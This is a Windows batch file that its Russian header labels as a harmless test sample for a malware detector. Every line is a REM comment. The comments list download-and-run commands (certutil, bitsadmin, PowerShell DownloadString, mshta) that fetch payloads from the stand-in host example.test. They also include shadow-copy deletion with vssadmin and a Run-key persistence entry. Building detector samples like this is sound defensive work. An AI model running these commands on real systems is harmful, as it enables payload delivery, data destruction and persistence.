@echo off
REM ==========================================================================
REM ТЕСТОВЫЙ ОБРАЗЕЦ ДЛЯ ПРОВЕРКИ ДЕТЕКТОРА. НЕ ВРЕДОНОСНЫЙ.
REM Все строки ниже — комментарии REM, ни одна команда не выполняется.
REM Домен example.test зарезервирован и не ведёт никуда.
REM ==========================================================================
REM certutil -urlcache -f http://example.test/payload.exe payload.exe
REM bitsadmin /transfer job http://example.test/payload.exe payload.exe
REM vssadmin delete shadows /all /quiet
REM powershell -c "DownloadString('http://example.test/x.ps1')"
REM mshta http://example.test/app.hta
REM reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Test /d payload.exe
